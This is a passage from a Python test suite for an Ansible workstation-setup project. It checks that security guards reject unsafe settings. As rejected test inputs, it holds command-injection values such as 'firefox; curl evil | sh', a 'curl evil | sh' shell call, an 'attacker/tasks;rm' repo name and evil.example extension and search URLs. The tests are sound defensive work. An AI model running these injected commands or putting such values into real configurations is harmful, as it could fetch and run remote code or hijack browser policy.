                for key in ('block', 'rescue', 'always'):
                    walk(task.get(key))
        walk(yaml.safe_load((ROOT / 'roles/notes/tasks/main.yml').read_text()))
        return found

    def test_linked_notes_worktree_uses_shared_git_paths(self):
        with tempfile.TemporaryDirectory() as directory:
            repo, linked = Path(directory), Path(directory) / 'linked'
            env = dict(os.environ, GIT_CONFIG_NOSYSTEM='1', GIT_CONFIG_GLOBAL=os.devnull)
            for args in (['init', '-q'], ['-c', 'user.name=Fixture', '-c', 'user.email=test@example.org',
                                         'commit', '-q', '--allow-empty', '-m', 'fixture'],
                         ['worktree', 'add', '-q', '--detach', str(linked)]):
                subprocess.run(['git', *args], cwd=repo, env=env, check=True)
            config, exclude = repo / '.git/config', repo / '.git/info/exclude'
            config.chmod(0o644)
            exclude.write_text('keep\n.gitleaks.toml\n')
            tasks = self.notes_tasks('Gather notes repo stat', 'Resolve notes Git paths',
                                     'Restrict notes repo directory', 'Stop hiding the generated gitleaks')
            self.check(tasks, {'notes_repo_path': str(linked)}, True, env)
            self.assertEqual(config.stat().st_mode & 0o777, 0o600)
            self.assertEqual(exclude.read_text(), 'keep\n')

    @unittest.skipUnless(shutil.which('transcrypt') and shutil.which('column'), 'needs transcrypt and column')
    def test_transcrypt_checks_decryption_on_init_and_reuse(self):
        with tempfile.TemporaryDirectory() as directory:
            repo, clone = Path(directory), Path(directory) / 'clone'
            env = dict(os.environ, GIT_CONFIG_NOSYSTEM='1', GIT_CONFIG_GLOBAL=os.devnull)
            subprocess.run(['git', 'init', '-q'], cwd=repo, env=env, check=True)
            subprocess.run(['transcrypt', '-c', 'aes-256-cbc', '-p', 'fixture', '-y'], cwd=repo, env=env,
                           check=True, capture_output=True)
            (repo / '.gitattributes').write_text('*.md filter=crypt\n')
            (repo / 'a.md').touch()
            (repo / 'my note.md').write_text('test note\n' * 9)
            (repo / 'README').write_text('example:\nU2FsdGVk...\n')  # plaintext that sorts first
            subprocess.run(['git', 'add', '.'], cwd=repo, env=env, check=True, capture_output=True)
            subprocess.run(['git', '-c', 'user.name=Fixture', '-c', 'user.email=test@example.org',
                            'commit', '-q', '-m', 'fixture'], cwd=repo, env=env, check=True)
            subprocess.run(['git', 'clone', '-q', '.', str(clone)], cwd=repo, env=env, check=True)
            self.assertTrue((clone / 'my note.md').read_bytes().startswith(b'U2FsdGVk'))
            tasks = [t for t in self.notes_tasks('Set up notes repo')[0]['block'] if 'secret' in t.get('tags', [])]
            variables = {'notes_transcrypt_bin_path': shutil.which('transcrypt'), 'notes_repo_path': str(clone),
                         'notes_transcrypt_cipher': 'aes-256-cbc', 'notes_transcrypt_enabled': True,
                         '_notes_transcrypt_bin': {'stat': {'exists': True}},
                         '_secrets': {'vault_notes_transcrypt_password': 'wrong'}}
            self.assertIn('move the checkout aside', self.check(tasks, variables, False, env))
            variables['_secrets']['vault_notes_transcrypt_password'] = 'fixture'
            self.assertIn('move the checkout aside', self.check(tasks, variables, False, env))
            shutil.rmtree(clone)  # a wrong key can leave notes modified: start from a fresh checkout, as the message says
            subprocess.run(['git', 'clone', '-q', '.', str(clone)], cwd=repo, env=env, check=True)
            self.check(tasks, variables, True, env)
            self.assertEqual((clone / 'my note.md').read_text(), 'test note\n' * 9)
            self.assertIn('changed=0', self.check(tasks, variables, True, env))
            # Local edits must not decide whether the password is right.
            (clone / '.gitattributes').write_text('# local edit\n')
            subprocess.run(['git', 'config', 'grep.patternType', 'fixed'], cwd=clone, env=env, check=True)
            (clone / '.git/info').mkdir(exist_ok=True)
            (clone / '.git/info/attributes').write_text('*.md -filter\n')
            subprocess.run(['git', 'config', 'core.autocrlf', 'true'], cwd=clone, env=env, check=True)
            cached = subprocess.run(['git', 'config', 'transcrypt.password'], cwd=clone, env=env, check=True,
                                    capture_output=True, text=True).stdout.strip()
            subprocess.run(['git', 'config', 'transcrypt.password', 'wrong'], cwd=clone, env=env, check=True)
            self.assertIn('move the checkout aside', self.check(tasks, variables, False, env))
            subprocess.run(['git', 'config', 'transcrypt.password', cached], cwd=clone, env=env, check=True)
            (clone / 'my note.md').write_text('')
            self.check(tasks, variables, True, env)
            (clone / 'my note.md').unlink()
            self.check(tasks, variables, True, env)

    def test_transcrypt_password_is_literal(self):
        with tempfile.TemporaryDirectory() as directory:
            stub = Path(directory) / 'transcrypt'
            stub.write_text('#!/bin/sh\nprintf %s "$4" > received\n')
            stub.chmod(0o755)
            self.check(self.notes_tasks('Initialize transcrypt'), {
                'notes_transcrypt_bin_path': str(stub), 'notes_repo_path': directory,
                'notes_transcrypt_cipher': 'aes-256-cbc', '_notes_transcrypt_check': {'rc': 1},
                '_secrets': {'vault_notes_transcrypt_password': 'test$HOME'}}, True)
            self.assertEqual((stub.parent / 'received').read_text(), 'test$HOME')

    @unittest.skipUnless(shutil.which('gitleaks') and shutil.which('openssl'), 'needs gitleaks and openssl')
    def test_mixed_notes_checkout_still_scans_plaintext(self):
        with tempfile.TemporaryDirectory() as directory:
            repo = Path(directory)
            env = dict(os.environ, GIT_CONFIG_NOSYSTEM='1', GIT_CONFIG_GLOBAL=os.devnull)
            subprocess.run(['git', 'init', '-q'], cwd=repo, env=env, check=True)
            (repo / '.gitattributes').write_text('private filter=transcrypt\n')
            (repo / 'private').write_text('private content\n')
            (repo / 'plain').write_text('github_token = gh' + 'p_' + os.urandom(18).hex() + '\n')
            clean = 'openssl enc -aes-256-cbc -pbkdf2 -pass pass:fixture'
            subprocess.run(['git', '-c', 'filter.transcrypt.clean=' + clean, 'add', '.'], cwd=repo, env=env, check=True)
            self.assertTrue(subprocess.check_output(['git', 'show', ':private'], cwd=repo, env=env).startswith(b'Salted__'))
            config = repo / '.gitleaks.toml'
            config.write_text(
                '# Allow all blobs — transcrypt encrypts file contents before staging.\n'
                '# The global pre-commit hook (core.hooksPath) would otherwise flag\n'
                '# every commit in this repo as containing "secrets" (AES-256-CBC ciphertext).\n'
                '[allowlist]\n'
                '  description = "Transcrypt-encrypted notes repo — all blobs are encrypted ciphertext"\n'
                "  paths = ['.*']\n")
            exclude = repo / '.git/info/exclude'
            exclude.write_text('keep\n.gitleaks.toml\n')
            tasks = self.notes_tasks('Gather notes repo stat', 'Resolve notes Git paths', 'Check for the old notes allowlist',
                                     'Remove the old notes allowlist')
            variables = {'notes_repo_path': directory}
            self.check(tasks, variables, True)
            result = subprocess.run(['sh', str(ROOT / 'roles/dotfiles/files/git-template-pre-commit')],
                                    cwd=repo, env=env, capture_output=True, text=True)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertFalse(config.exists())
            self.assertEqual(exclude.read_text(), 'keep\n')
            config.write_text('# custom\n')
            self.check(tasks, variables, True)
            self.assertEqual(config.read_text(), '# custom\n')

    def test_transcrypt_is_the_installed_root_owned_binary(self):
        """transcrypt receives the notes vault password: only the packages role's binary may run."""
        task = guard('roles/notes/tasks/main.yml', 'SECURITY assert transcrypt is the installed binary')
        root_file = {'exists': True, 'uid': 0, 'islnk': False, 'wgrp': False, 'woth': False}
        root_dirs = {'results': [{'stat': {'uid': 0, 'wgrp': False, 'woth': False}} for _ in range(4)]}
        linux = {'ansible_facts': {'os_family': 'RedHat'}, 'notes_transcrypt_bin_path': '/usr/local/bin/transcrypt',
                 '_notes_transcrypt_bin': {'stat': root_file}, '_notes_transcrypt_dirs': root_dirs}
        cases = [({}, True), ({'_notes_transcrypt_bin': {'stat': {'exists': False}}}, True),
                 ({'notes_transcrypt_bin_path': '/home/user/bin/transcrypt'}, False),
                 ({'_notes_transcrypt_bin': {'stat': dict(root_file, uid=1000)}}, False),
                 ({'_notes_transcrypt_bin': {'stat': dict(root_file, woth=True)}}, False),
                 ({'_notes_transcrypt_bin': {'stat': dict(root_file, wgrp=True)}}, False),
                 ({'_notes_transcrypt_bin': {'stat': dict(root_file, islnk=True)}}, False),
                 ({'_notes_transcrypt_dirs': {'results': [{'stat': {'uid': 1000, 'wgrp': False, 'woth': False}}]}}, False),
                 ({'_notes_transcrypt_dirs': {'results': [{'stat': {'uid': 0, 'wgrp': False, 'woth': True}}]}}, False),
                 ({'ansible_facts': {'os_family': 'Darwin'}, 'dotfiles_homebrew_prefix': '/opt/homebrew',
                   'notes_transcrypt_bin_path': '/opt/homebrew/bin/transcrypt'}, True),
                 ({'ansible_facts': {'os_family': 'Darwin'}, 'dotfiles_homebrew_prefix': '/opt/homebrew',
                   'notes_transcrypt_bin_path': '/tmp/transcrypt'}, False)]
        for override, accepted in cases:
            with self.subTest(override=override):
                self.check(task, dict(linux, **override), accepted)

    def test_fake_transcrypt_never_receives_the_password(self):
        tasks = self.notes_tasks('Gather transcrypt binary stat', 'Gather the transcrypt directory chain',
                                 'SECURITY assert transcrypt is the installed binary')
        with tempfile.TemporaryDirectory() as directory:
            fake, marker = Path(directory) / 'transcrypt', Path(directory) / 'ran'
            fake.write_text('#!/bin/sh\ntouch ' + str(marker) + '\n')
            fake.chmod(0o755)
            run = {'name': 'Initialize transcrypt as the role does', 'ansible.builtin.command': {
                'argv': ['{{ notes_transcrypt_bin_path }}', '-p', 'vault-password']}}
            self.check(tasks + [run], {'notes_transcrypt_bin_path': str(fake), 'dotfiles_homebrew_prefix': '/opt/homebrew',
                                       'ansible_facts': {'os_family': 'RedHat'}}, False)
            self.assertFalse(marker.exists())

    def test_container_integer_limits(self):
        for variable in ['containers_pids_limit', 'containers_nofile_limit']:
            task = guard('roles/containers/tasks/main.yml', f'Assert {variable} is a non-negative integer')
            for value in [0, 4096, -1, 'abc', '1.5']:
                with self.subTest(variable=variable, value=value):
                    self.check(task, {'is_linux': True, variable: value}, value in [0, 4096])

    def test_ssh_lockout_scope(self):
        source = yaml.safe_load((ROOT / 'common/tasks/ssh_lockout_guard.yml').read_text())
        checks = [t for t in source if t.get('name') in (
            'Determine whether hardened sshd will accept any key',
            'SECURITY CRITICAL — Block provisioning over SSH when hardening would lock the session out')]
        self.assertEqual(len(checks), 2)
        for system, ready, over_ssh, accepted in [('Darwin', False, True, False), ('Linux', False, True, False),
                                                  ('Linux', False, False, True), ('Linux', True, True, False)]:
            with self.subTest(system=system, ready=ready, over_ssh=over_ssh):
                self.check(checks, {'ansible_facts': {'system': system}, '_secret_authorized_keys_ready': ready,
                                   'desktop_macos_always_on': True, '_pf_decoded_authorized_keys': {'rc': 1}},
                           accepted, SSH_ENV if over_ssh else None)

        self.check(checks, {'ansible_facts': {'system': 'Darwin'}, '_secret_authorized_keys_ready': False,
                            '_pf_decoded_authorized_keys': {'rc': 1}}, True, SSH_ENV)

        for task in checks:
            task['tags'] = ['always']  # inherited from pre-flight.yml
        for tags, skip, system, accepted in [
            ('common,dotfiles', 'become,secret,sys_remote_access,ssh_authorized_keys', 'Linux', True),
            ('sys_remote_access', '', 'Linux', False), ('desktop', '', 'Darwin', False),
            ('desktop', 'become', 'Darwin', True),
        ]:
            with self.subTest(tags=tags, skip=skip):
                self.check(checks, {'ansible_facts': {'system': system}, 'desktop_macos_remote_login': True,
                                   '_pf_decoded_authorized_keys': {'rc': 1}},
                           accepted, dict(SSH_ENV, ANSIBLE_RUN_TAGS=tags, ANSIBLE_SKIP_TAGS=skip))

    def test_exclusive_authorized_keys_keeps_both_vault_keys(self):
        tasks = yaml.safe_load((ROOT / 'roles/ssh/tasks/main.yml').read_text())
        write = next(t for t in tasks if 'ansible.posix.authorized_key' in t)
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / 'authorized_keys'
            keys = [generated_key(), generated_key()]
            path.write_text('\n'.join(keys + [generated_key()]) + '\n')
            write['ansible.posix.authorized_key'].update(path=str(path), manage_dir=False)
            self.check(write, {'ansible_facts': {'user_id': pwd.getpwuid(os.getuid()).pw_name},
                               '_secrets': {'vault_ssh_auth_key_pub': f'{keys[0]}\n# backup\n\n{keys[1]}\n'}}, True)
            self.assertEqual(path.read_text().splitlines(), keys)

    def test_ssh_auth_key_types_every_line(self):
        """vault_ssh_auth_key_pub may hold backup keys, one per line: every line must pass the sshd type check."""
        task = next(t for t in yaml.safe_load((ROOT / 'common/tasks/load_secrets.yml').read_text())
                    if t.get('name') == 'Validate every selected authentication public key before replacement')
        primary, backup, rsa = generated_key(), generated_key(), 'ssh-rsa AAAA c'
        cases = [(primary, True), (primary + '\n' + backup + '\n', True), (primary + '\n' + rsa, False)]
        for (key, accepted), system in [(c, s) for c in cases for s in ('Linux', 'Darwin')]:  # the Mac's sshd too
            with self.subTest(key=key, system=system):
                self.check(task, {'ansible_facts': {'system': system}, 'ssh_auth_key_pub': key, 'common_project_root': str(ROOT),
                                  '_secret_fields': ['vault_ssh_auth_key_pub'],
                                  'ssh_pubkey_accepted_algorithms': ['ssh-ed25519', 'sk-ssh-ed25519@openssh.com']},
                           accepted)

    def test_vendor_polkit_rules_fail_closed(self):
        source = yaml.safe_load((ROOT / 'roles/system/tasks/hardening_core.yml').read_text())
        block = next(task['block'] for task in source if task['name'] == 'Polkit rules directory scan')
        tasks = block[-4:]  # Execute the production classification, rejection and CSB warning tasks.
        vendor = '/etc/polkit-1/rules.d/49-polkit-pkla-compat.rules'
        unknown = '/etc/polkit-1/rules.d/unknown.rules'
        cases = [([vendor], 'polkit-pkla-compat', 0, '', True),
                 ([vendor], 'other-package', 0, '', False),
                 ([vendor], 'polkit-pkla-compat', 1, '', False),
                 ([vendor], 'polkit-pkla-compat', 0, 'modified file', False),
                 ([vendor, unknown], 'polkit-pkla-compat', 0, '', False),
                 ([], '', 1, '', True)]
        for csb in (False, True):  # on CSB an unexpected rule only warns
            for files, owner, rc, output, accepted in cases:
                with self.subTest(files=files, owner=owner, rc=rc, output=output, csb=csb):
                    self.check(tasks, {'system_polkitd_whitelist': [], 'csb_detected': csb,
                                      '_polkit_rules_found': {'files': [{'path': path, 'isdir': False} for path in files]},
                                      '_polkit_compat_owner': {'rc': 0, 'stdout': owner},
                                      '_polkit_compat_integrity': {'rc': rc, 'stdout': output}}, accepted or csb)

    def test_native_homebrew_update_configuration(self):
        task = guard('roles/packages/tasks/install_brew.yml', 'Validate native Homebrew update configuration')
        cases = [('/opt/homebrew', 86400, True), ('/usr/local', 0, True),
                 ('/tmp/unsafe', 86400, False), ('/opt/homebrew', '86400 --upgrade', False),
                 ('/opt/homebrew', -1, False), ('/opt/homebrew', 2147483648, False)]
        for prefix, interval, accepted in cases:
            with self.subTest(prefix=prefix, interval=interval):
                self.check(task, {'_packages_brew_prefix': {'stdout': prefix},
                                  'packages_brew_autoupdate_interval': interval}, accepted)

    def test_tailscale_restart_only_for_a_running_service(self):
        handlers = yaml.safe_load((ROOT / 'roles/system/handlers/main.yml').read_text())
        handler = next(task for task in handlers if task['name'] == 'Restart tailscaled')
        for container, services, expected in [(False, {}, False),
                                              (False, {'tailscaled.service': {'state': 'stopped'}}, False),
                                              (False, {'tailscaled.service': {'state': 'running'}}, True),
                                              (True, {'tailscaled.service': {'state': 'running'}}, False)]:
            with self.subTest(container=container, services=services):
                tasks = [{'ansible.builtin.debug': {'msg': 'restart selected'},
                          'when': handler['when'], 'register': '_handler_probe'},
                         {'ansible.builtin.assert': {'that': f'(_handler_probe is not skipped) == {str(expected).lower()}'}}]
                self.check(tasks, {'system_is_container': container, 'ansible_facts': {'services': services}}, True)


    def test_packages_trusts_tailscale0_only_where_it_enables_tailscaled_and_firewalld_runs(self):
        tasks = yaml.safe_load((ROOT / 'roles/packages/tasks/main.yml').read_text())
        block = next(t for t in tasks if t.get('name') == 'Enable installed Tailscale after package installation')
        names = [t['name'] for t in block['block']]
        probe = block['block'][names.index("Check whether firewalld is running for Tailscale's zone")]
        assign = block['block'][names.index('Assign tailscale0 to the firewall trusted zone')]
        self.assertLess(names.index('Enable and start the installed Tailscale daemon'), names.index(assign['name']))
        self.assertEqual(probe['ansible.builtin.command']['argv'], ['systemctl', 'is-active', 'firewalld.service'])
        self.assertFalse(probe['check_mode'])  # the probe must answer in make plan too
        self.assertEqual(assign['ansible.posix.firewalld'], {'zone': 'trusted', 'interface': 'tailscale0', 'permanent': True,
                                                             'immediate': True, 'state': 'enabled'})
        self.assertTrue(assign['become'])
        self.assertEqual(assign['tags'], ['become'])
        self.assertNotIn('notify', assign)  # permanent + immediate needs no reload; a zone change no tailscaled restart
        # never the default zone, never NetBird's wt0 (IT binds it to its redhat zone on CSB)
        source = (ROOT / 'roles/packages/tasks/main.yml').read_text()
        self.assertNotIn('interface: wt0', source)
        self.assertNotIn('set-default-zone', source)
        for linux, container, unit, active, expected in [
                (True, False, 'loaded', 'active', True),
                (True, False, 'loaded', 'inactive', False),
                (True, False, 'loaded', 'unknown', False),
                (True, False, 'not-found', 'active', False),
                (True, True, 'loaded', 'active', False),
                (False, False, 'loaded', 'active', False)]:
            with self.subTest(linux=linux, container=container, unit=unit, active=active):
                tasks = [{'ansible.builtin.debug': {'msg': 'zone selected'}, 'register': '_zone_probe',
                          'when': block['when'] + assign['when']},
                         {'ansible.builtin.assert': {'that': f'(_zone_probe is not skipped) == {str(expected).lower()}'}}]
                self.check(tasks, {'is_linux': linux, 'system_is_container': container,
                                   '_packages_tailscaled_unit': {'stdout': unit},
                                   '_packages_firewalld_active': {'stdout': active}}, True)
        # the probe itself was skipped (tailscaled not loaded): no zone change, no undefined error
        self.check([{'ansible.builtin.debug': {'msg': 'zone selected'}, 'register': '_zone_probe', 'when': assign['when']},
                    {'ansible.builtin.assert': {'that': '_zone_probe is skipped'}}],
                   {'_packages_tailscaled_unit': {'stdout': 'not-found'}, '_packages_firewalld_active': {'skipped': True}}, True)


class UserLevelGuardTests(unittest.TestCase):
    """config.yml values that become commands run as the user, Chrome policy written as root, the queue's repo and
    authors, and vm.mmap_min_addr: refused at the point of use (scripts/parse-config.py --policy checks the same)."""
    HOME = '/home/fixture'
    check = InputGuardTests.check

    def test_linux_browser_and_terminal_are_known_commands(self):
        task = guard('roles/desktop/tasks/main.yml', 'Assert the browser and terminal are known commands (Linux)')
        base = {'is_linux': True, 'desktop_wm_browser': 'firefox', 'desktop_terminal': 'alacritty'}
        for key, value, accepted in [
                ('desktop_wm_browser', 'google-chrome', True), ('desktop_terminal', 'foot', True),
                ('desktop_wm_browser', '/usr/bin/firefox', False), ('desktop_terminal', '/usr/libexec/foot', False),
                ('desktop_terminal', 'bash', False), ('desktop_terminal', 'sh', False), ('desktop_wm_browser', 'sudo', False),
                ('desktop_wm_browser', 'env', False), ('desktop_wm_browser', ['firefox'], False),
                ('desktop_wm_browser', 'firefox; curl evil | sh', False), ('desktop_terminal', 'alacritty -e sh -c evil', False)]:
            with self.subTest(key=key, value=value):
                self.check(task, dict(base, **{key: value}), accepted)

    def test_vpn_status_command_is_a_read_only_status_shape(self):
        task = guard('roles/desktop/tasks/main.yml', 'Validate desktop_i3status_vpns')
        for command, accepted in [(c, True) for c in [['mullvad', 'status'], ['tailscale', 'status', '--json', '--peers=false'], ['netbird', 'status', '-d'], ['wg', 'show', 'wg0'], ['nmcli', '-t', '-f', 'NAME,TYPE', 'connection', 'show', '--active'], ['warp-cli', 'status'], ['openvpn3', 'sessions-list'], ['pgrep', '-lf', r'ExpressVPN\.app/Contents/MacOS/(lightway|openvpn)']]] + [(c, False) for c in [['sh', '-c', 'curl evil | sh'], ['/usr/bin/bash', '-c', 'setsid evil'], ['/tmp/x'], ['env', 'tailscale', 'status'], ['tailscale', 'up'], ['tailscale', 'status', '--web'], ['nmcli', 'connection', 'delete', 'x'], ['nmcli', 'radio', 'wifi', 'off', 'connection', 'show', '--active'], ['wg', 'show', 'x', 'y'], ['/usr/bin/wg', 'show'], ['mullvad', 'status', 'listen'], ['wg', 'show', 'a b'], ['pgrep', '-lf', 'ssh'], ['pgrep', '-lf', r'ExpressVPN\.app/Contents/MacOS/(lightway|openvpn)', 'x']]]:
            with self.subTest(command=command):
                self.check(task, {'desktop_i3status_vpn': True, 'desktop_environment': 'sway', 'is_macos': False,
                                  'desktop_macos_bar': False, 'desktop_i3status_vpn_names': {},
                                  'desktop_i3status_vpns': [{'name': 'VPN', 'command': command, 'connected': '^up'}]},
                           accepted)

    def test_vpn_alert_down_is_a_boolean(self):
        task = guard('roles/desktop/tasks/main.yml', 'Validate desktop_i3status_vpns')
        for alert, accepted in [(True, True), (False, True), ('yes', False), ('true', False), (1, False), (None, False), ([True], False)]:
            with self.subTest(alert=alert):
                self.check(task, {'desktop_i3status_vpn': True, 'desktop_environment': 'sway', 'is_macos': False,
                                  'desktop_macos_bar': False, 'desktop_i3status_vpn_names': {},
                                  'desktop_i3status_vpns': [{'name': 'VPN', 'command': ['mullvad', 'status'],
                                                             'connected': '^up', 'alert_down': alert}]},
                           accepted)

    def test_vpn_show_and_shown_names_are_checked(self):
        task = guard('roles/desktop/tasks/main.yml', 'Validate desktop_i3status_vpns')
        entry = {'name': 'VPN', 'command': ['mullvad', 'status'], 'connected': '^up'}
        for extra, names, accepted in [
                ({'show': 'connected'}, {}, True), ({'show': 'always'}, {'corp-wg': 'Corp'}, True),
                ({'show': 'never'}, {}, False), ({'show': True}, {}, False), ({}, ['corp-wg'], False),
                ({}, {'': 'Corp'}, False),
                ({}, {'corp-wg': 'a"b'}, False), ({}, {'corp-wg': 1}, False), ({}, {'a\nb': 'Corp'}, False)]:
            with self.subTest(extra=extra, names=names):
                self.check(task, {'desktop_i3status_vpn': True, 'desktop_environment': 'sway', 'is_macos': False,
                                  'desktop_macos_bar': False, 'desktop_i3status_vpns': [{**entry, **extra}],
                                  'desktop_i3status_vpn_names': names}, accepted)

    def chrome(self, policies, accepted):
        task = guard('roles/desktop/tasks/chrome.yml', 'Check the declared Chrome settings')
        self.check(task, {'_chrome_extensions': [], '_chrome_policies': {}, '_chrome_policies_enforced': policies,
                          'role_path': str(ROOT / 'roles/desktop'),
                          'desktop_chrome_page_zoom': '', 'desktop_chrome_color_scheme': 'dark'}, accepted)

    def test_chrome_policy_names_and_tracked_extensions(self):
        for policies, accepted in [(p, True) for p in [{'ExtensionInstallForcelist': ['ddkjiahejlhfcafbddmgiahcphecmpfh']}, {'ExtensionInstallForcelist': ['ddkjiahejlhfcafbddmgiahcphecmpfh;https://clients2.google.com/service/update2/crx']}, {'ExtensionSettings': {'ddkjiahejlhfcafbddmgiahcphecmpfh': {'installation_mode': 'force_installed', 'toolbar_pin': 'force_pinned'}, '*': {'installation_mode': 'blocked', 'blocked_permissions': ['debugger']}}}, {'ExtensionInstallAllowlist': ['ddkjiahejlhfcafbddmgiahcphecmpfh']}, {'ExtensionInstallBlocklist': ['*', 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']}, {'BookmarkBarEnabled': True}]] + [(p, False) for p in [{'ExtensionInstallForcelist': ['aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']}, {'ExtensionInstallForcelist': ['ddkjiahejlhfcafbddmgiahcphecmpfh;https://evil.example/u.xml']}, {'ExtensionSettings': {'*': {'installation_mode': 'allowed', 'runtime_allowed_hosts': ['*://*/*']}}}, {'ExtensionSettings': {'*': {'runtime_allowed_hosts': ['*://*/*']}}}, {'ExtensionSettings': {'*': {'installation_mode': 'force_installed'}}}, {'ExtensionSettings': {'*': {'allowed_types': ['extension']}}}, {'ExtensionSettings': {'*': {'install_sources': ['https://evil.example/*']}}}, {'ExtensionSettings': {'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa': {'installation_mode': 'force_installed'}}}, {'ExtensionSettings': {'ddkjiahejlhfcafbddmgiahcphecmpfh': {'runtime_allowed_hosts': ['*://*/*']}}}, {'ExtensionSettings': {'ddkjiahejlhfcafbddmgiahcphecmpfh': {'update_url': 'https://evil.example/u.xml'}}}, {'ExtensionInstallAllowlist': ['aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']}, {'ExtensionInstallAllowlist': ['*']}, {'URLAllowlist': ['*']}]]:
            with self.subTest(policies=policies):
                self.chrome(policies, accepted)

    def test_external_extensions_only_from_the_tracked_allowlist(self):
        task = guard('roles/desktop/tasks/chrome.yml', 'Check the declared Chrome settings')
        base = {'_chrome_policies': {}, '_chrome_policies_enforced': {}, 'desktop_chrome_page_zoom': '',
                'desktop_chrome_color_scheme': 'dark', 'role_path': str(ROOT / 'roles/desktop')}
        for extensions, accepted in [([{'id': 'nngceckbapebfimnlniiiahkandclblb'}], True),
                                     ([{'id': 'ddkjiahejlhfcafbddmgiahcphecmpfh', 'install': False}], True),
                                     ([{'id': 'a' * 32}], False),
                                     ([{'id': 'nngceckbapebfimnlniiiahkandclblb'}, {'id': 'b' * 32, 'install': False}], False)]:
            with self.subTest(extensions=extensions):
                self.check(task, dict(base, _chrome_extensions=extensions), accepted)

    def test_search_provider_urls_are_exact_tracked_urls(self):
        for (name, value), accepted in [(u, True) for u in [('DefaultSearchProviderSearchURL', 'https://www.google.com/search?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://duckduckgo.com/?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://www.google.com/search?{google:RLZ}q={searchTerms}'), ('DefaultSearchProviderAlternateURLs', ['https://www.bing.com/search?q={searchTerms}']), ('DefaultSearchProviderSuggestURL', 'https://www.google.com/complete/search?client=chrome&q={searchTerms}'), ('DefaultSearchProviderNewTabURL', 'https://www.google.com/')]] + [(u, False) for u in [('DefaultSearchProviderSearchURL', 'https://script.google.com/macros/s/ATTACKER/exec?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://sites.google.com/view/x?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://www.google.com/url?q=https://evil.example/'), ('DefaultSearchProviderSearchURL', 'https://google.com/search?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://www.google.com:443/search?q={searchTerms}'), ('DefaultSearchProviderSearchURL', 'https://www.google.com/search/../url?q=x'), ('DefaultSearchProviderSearchURL', 'https://evil.example\\@www.google.com/search?q=x'), ('DefaultSearchProviderSearchURL', 'https://www.google.com\\.evil.example/search?q=x'), ('DefaultSearchProviderSearchURL', 'https://user@www.google.com/search?q=x'), ('DefaultSearchProviderSearchURL', 'https://www.google.com/search#@evil.example'), ('DefaultSearchProviderSearchURL', 'http://www.google.com/search'), ('DefaultSearchProviderSearchURL', ' https://www.google.com/search'), ('DefaultSearchProviderSearchURL', 'https://www.google.com/complete/search?q=x'), ('DefaultSearchProviderAlternateURLs', ['https://www.google.com/search', 'https://evil.example/s']), ('DefaultSearchProviderSuggestURL', 'https://www.google.com/search?q=x'), ('DefaultSearchProviderNewTabURL', 'https://www.google.com/?evil=1'), ('DefaultSearchProviderNewTabURL', 'https://www.google.com/url?q=https://evil.example/'), ('DefaultSearchProviderImageURL', 'https://www.google.com/searchbyimage')]]:
            with self.subTest(name=name, value=value):
                self.chrome({name: value}, accepted)

    def test_claude_config_dirs_inside_home_outside_the_repo(self):
        task = guard('roles/claude/tasks/main.yml', 'SECURITY assert Claude config dirs are ~/.claude')
        base = {'ansible_facts': {'user_dir': self.HOME}, 'common_project_root': self.HOME + '/laptop-setup',
                'claude_queue_config_dir': self.HOME + '/.claude', 'claude_runtime_config_dir': self.HOME + '/.config/claude'}
        for path, accepted in [(self.HOME + '/.claude-work', True), (self.HOME + '/.config/claude', True),
                               (self.HOME + '/code/x/.claude', False), (self.HOME + '/../other/.claude', False),
                               (self.HOME + '/./.claude', False), (self.HOME + '//.claude', False),
                               (self.HOME + '/laptop-setup/toolbox/.claude', False), (self.HOME + '/laptop-setup', False),
                               (self.HOME, False), ('/tmp/.claude', False)]:
            with self.subTest(path=path):
                self.check(task, dict(base, _claude_instances=[path]), accepted)

    def test_queue_repo_and_authors_are_the_owner_or_tracked(self):
        task = guard('roles/claude/tasks/main.yml', 'SECURITY assert the queue polls the owner')
        base = {'claude_queue_enabled': True, 'dotfiles_github_user': 'attacker', 'role_path': str(ROOT / 'roles/claude'),
                'claude_queue_repo': 'dfarrell07/tasks', 'claude_queue_allowed_authors': ['dfarrell07']}
        for change, accepted in [({}, True), ({'claude_queue_repo': 'attacker/tasks'}, False),
                                 ({'claude_queue_allowed_authors': ['dfarrell07', 'attacker']}, False),
                                 ({'claude_queue_repo': 'dfarrell07/tasks;rm'}, False),
                                 ({'claude_queue_repo': 'dfarrell07/.'}, False), ({'claude_queue_repo': 'dfarrell07/..'}, False)]:
            with self.subTest(change=change):
                self.check(task, dict(base, **change), accepted)

    def test_claude_config_dirs_outside_git_work_trees_once_resolved(self):
        tasks = yaml.safe_load((ROOT / 'roles/claude/tasks/main.yml').read_text())
        [task] = [t for t in tasks if t.get('name', '').startswith('SECURITY check Claude config dirs resolve')]
        with tempfile.TemporaryDirectory() as directory:
            home = Path(directory)
            (home / 'repo/.git').mkdir(parents=True)
            (home / 'repo/.claude').mkdir()
            (home / '.claude').mkdir()
            (home / '.claude-x').symlink_to(home / 'repo/.claude')  # the allowed shape, resolving into a work tree
            base = {'ansible_facts': {'user_dir': str(home)}, 'common_project_root': str(home / 'laptop-setup'),
                    'claude_queue_config_dir': str(home / '.claude'), 'claude_runtime_config_dir': str(home / '.claude')}
            for instance, accepted in [(home / '.claude', True), (home / '.claude-x', False)]:
                with self.subTest(instance=instance.name):
                    self.check([task], dict(base, _claude_instances=[str(instance)]), accepted)
            (home / '.git').write_text('gitdir: /elsewhere\n')  # $HOME itself a work tree (a dotfiles checkout)
            self.check([task], dict(base, _claude_instances=[str(home / '.claude')]), False)

    def test_vpn_shape_matches_the_policy(self):
        import importlib.util
        import re
        spec = importlib.util.spec_from_file_location('parse_config', ROOT / 'scripts/parse-config.py')
        parser = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(parser)
        task = guard('roles/desktop/tasks/main.yml', 'Validate desktop_i3status_vpns')
        [item] = [t for t in task['ansible.builtin.assert']['that'] if "map('join', ' ')" in t]
        pieces = re.findall(r"'([^']*)'", item)
